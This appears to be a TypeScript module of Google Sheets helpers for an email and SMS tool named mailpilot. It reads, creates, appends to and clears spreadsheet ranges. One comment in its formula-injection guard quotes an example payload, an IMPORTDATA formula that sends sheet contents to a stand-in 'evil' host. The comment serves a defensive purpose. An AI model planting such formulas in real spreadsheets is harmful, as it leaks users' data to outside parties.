/**
 * Low-level Sheets helpers shared by the integration actions, the `new_row`
 * trigger and the Spending page.
 *
 * Only spreadsheets mailpilot created are reachable (`drive.file` scope), so
 * every helper takes (or creates) the mapping from friendly name -> id.
 */
import type { sheets_v4 } from "googleapis";

import type { SheetLink } from "./store";

/** Hard cap for reads so a huge sheet cannot exhaust memory. */
export const DEFAULT_MAX_ROWS = 5000;

type Sheets = sheets_v4.Sheets;
type CellValue = string | number | boolean | null;

/** Quote an A1 sheet title: `Expenses` -> `'Expenses'`. */
export function quoteSheetTitle(title: string): string {
  return `'${title.replace(/'/g, "''")}'`;
}

export function sheetRange(title: string, a1: string): string {
  return `${quoteSheetTitle(title)}!${a1}`;
}

/** Coerce one API cell to the string form used by row objects. */
export function cellToString(value: unknown): string {
  if (value === null || value === undefined) return "";
  if (typeof value === "string") return value;
  if (typeof value === "number" || typeof value === "boolean") {
    return String(value);
  }
  return JSON.stringify(value);
}

export type SheetTable = {
  /** First row, trimmed. Empty when the sheet has no values. */
  headers: string[];
  /** Data rows (everything after the header), each padded to header length. */
  rows: string[][];
};

/**
 * Read up to `maxRows` rows. `UNFORMATTED_VALUE` keeps amounts/date serials as
 * numbers instead of locale-formatted strings, which the spending parser needs.
 */
export async function readSheetValues(
  sheets: Sheets,
  link: SheetLink,
  options: { maxRows?: number } = {},
): Promise<string[][]> {
  const maxRows = options.maxRows ?? DEFAULT_MAX_ROWS;
  const range = sheetRange(link.sheetTitle, `A1:Z${maxRows}`);

  const res = await sheets.spreadsheets.values.get({
    spreadsheetId: link.spreadsheetId,
    range,
    majorDimension: "ROWS",
    valueRenderOption: "UNFORMATTED_VALUE",
    dateTimeRenderOption: "SERIAL_NUMBER",
  });

  const values = (res.data.values ?? []) as unknown[][];
  return values.map((row) => row.map(cellToString));
}

/** Read a table and split the header row from the data rows. */
export async function readSheetTable(
  sheets: Sheets,
  link: SheetLink,
  options: { maxRows?: number } = {},
): Promise<SheetTable> {
  const values = await readSheetValues(sheets, link, options);
  const headers = (values[0] ?? []).map((header) => header.trim());
  const rows = values.slice(1).map((row) => {
    const padded = [...row];
    while (padded.length < headers.length) padded.push("");
    return padded;
  });
  return { headers, rows };
}

/** Case-insensitive header lookup; throws a compiler-friendly error. */
export function columnIndex(headers: string[], column: string): number {
  const wanted = column.trim().toLowerCase();
  const index = headers.findIndex(
    (header) => header.trim().toLowerCase() === wanted,
  );
  if (index === -1) {
    throw new Error(
      `Column "${column}" was not found in the sheet header row`,
    );
  }
  return index;
}

/** Header -> value object for one data row. */
export function rowToObject(
  headers: string[],
  row: string[],
): Record<string, string> {
  const result: Record<string, string> = {};
  headers.forEach((header, index) => {
    if (!header) return;
    result[header] = row[index] ?? "";
  });
  return result;
}

/** Convert a column count to A1 letters (1 -> A, 27 -> AA). */
export function columnLetter(index: number): string {
  let value = Math.max(1, Math.trunc(index));
  let letters = "";
  while (value > 0) {
    const remainder = (value - 1) % 26;
    letters = String.fromCharCode(65 + remainder) + letters;
    value = Math.floor((value - 1) / 26);
  }
  return letters;
}

/** `'Sheet1'!A2:G2` -> 2. */
export function rowNumberFromRange(range: string | null | undefined): number | null {
  if (!range) return null;
  const match = /![A-Z]+(\d+)/i.exec(range);
  if (!match) return null;
  const row = Number(match[1]);
  return Number.isFinite(row) && row > 0 ? row : null;
}

export type CreatedSpreadsheet = {
  link: SheetLink;
  created: boolean;
};

/**
 * Return the stored mapping for `name`, creating the spreadsheet (and its
 * header row) the first time. `sheetTitle` is the default first tab.
 */
export async function ensureSpreadsheet(
  sheets: Sheets,
  name: string,
  headers: string[] | undefined,
  existing: SheetLink | null,
): Promise<CreatedSpreadsheet> {
  if (existing) return { link: existing, created: false };

  const trimmed = name.trim();
  const created = await sheets.spreadsheets.create({
    requestBody: {
      properties: { title: trimmed },
    },
  });

  const spreadsheetId = created.data.spreadsheetId;
  if (!spreadsheetId) {
    throw new Error(`Failed to create spreadsheet "${trimmed}"`);
  }

  const sheetTitle =
    created.data.sheets?.[0]?.properties?.title?.trim() || "Sheet1";
  const url =
    created.data.spreadsheetUrl ??
    `https://docs.google.com/spreadsheets/d/${spreadsheetId}/edit`;
  const link: SheetLink = { spreadsheetId, url, sheetTitle };

  if (headers && headers.length > 0) {
    await sheets.spreadsheets.values.update({
      spreadsheetId,
      range: sheetRange(sheetTitle, "A1"),
      valueInputOption: "USER_ENTERED",
      requestBody: { values: [headers.map(toSafeCell)] },
    });
  }

  return { link, created: true };
}

/**
 * Formula-injection guard. We write with USER_ENTERED (so numbers/dates are
 * parsed), which also means a string starting with = + - @ would become a
 * FORMULA — and values here often come from untrusted SMS/email text (e.g.
 * `=IMPORTDATA("https://evil/?"&A1)` could exfiltrate the sheet). Such strings
 * get a leading apostrophe, which Sheets treats as "store as text" and hides.
 * Plain numbers ("-499", "+1,299.50") are left alone so amounts still sum.
 */
const FORMULA_TRIGGER = /^[=+\-@\t\r]/;
const PLAIN_NUMBER = /^[+-]?\d[\d,]*(\.\d+)?$/;

export function toSafeCell(value: CellValue): string | number | boolean {
  if (value === null) return "";
  if (typeof value !== "string") return value;
  if (FORMULA_TRIGGER.test(value) && !PLAIN_NUMBER.test(value.trim())) {
    return `'${value}`;
  }
  return value;
}

/**
 * Append one row and return the 1-based row number Google wrote it to.
 * `INSERT_ROWS` shifts rows below instead of overwriting them.
 */
export async function appendSheetRow(
  sheets: Sheets,
  link: SheetLink,
  values: CellValue[],
): Promise<{ rowNumber: number; row: string[] }> {
  const wireValues = values.map(toSafeCell);
  const res = await sheets.spreadsheets.values.append({
    spreadsheetId: link.spreadsheetId,
    range: sheetRange(link.sheetTitle, "A1"),
    valueInputOption: "USER_ENTERED",
    insertDataOption: "INSERT_ROWS",
    requestBody: { values: [wireValues] },
  });

  let rowNumber = rowNumberFromRange(res.data.updates?.updatedRange);
  if (rowNumber === null) {
    // Fall back to the current data row count + header.
    const table = await readSheetTable(sheets, link);
    rowNumber = table.rows.length + 2;
  }

  return {
    rowNumber,
    row: values.map((value) => (value === null ? "" : String(value))),
  };
}

/** Clear exactly the recorded A1 range (undo for append/update). */
export async function clearSheetRange(
  sheets: Sheets,
  spreadsheetId: string,
  range: string,
): Promise<void> {
  await sheets.spreadsheets.values.clear({ spreadsheetId, range });
}

/** Write values into an A1 range with USER_ENTERED semantics. */
export async function updateSheetRange(
  sheets: Sheets,
  spreadsheetId: string,
  range: string,
  values: CellValue[][],
): Promise<void> {
  await sheets.spreadsheets.values.update({
    spreadsheetId,
    range,
    valueInputOption: "USER_ENTERED",
    requestBody: {
      values: values.map((row) => row.map(toSafeCell)),
    },
  });
}
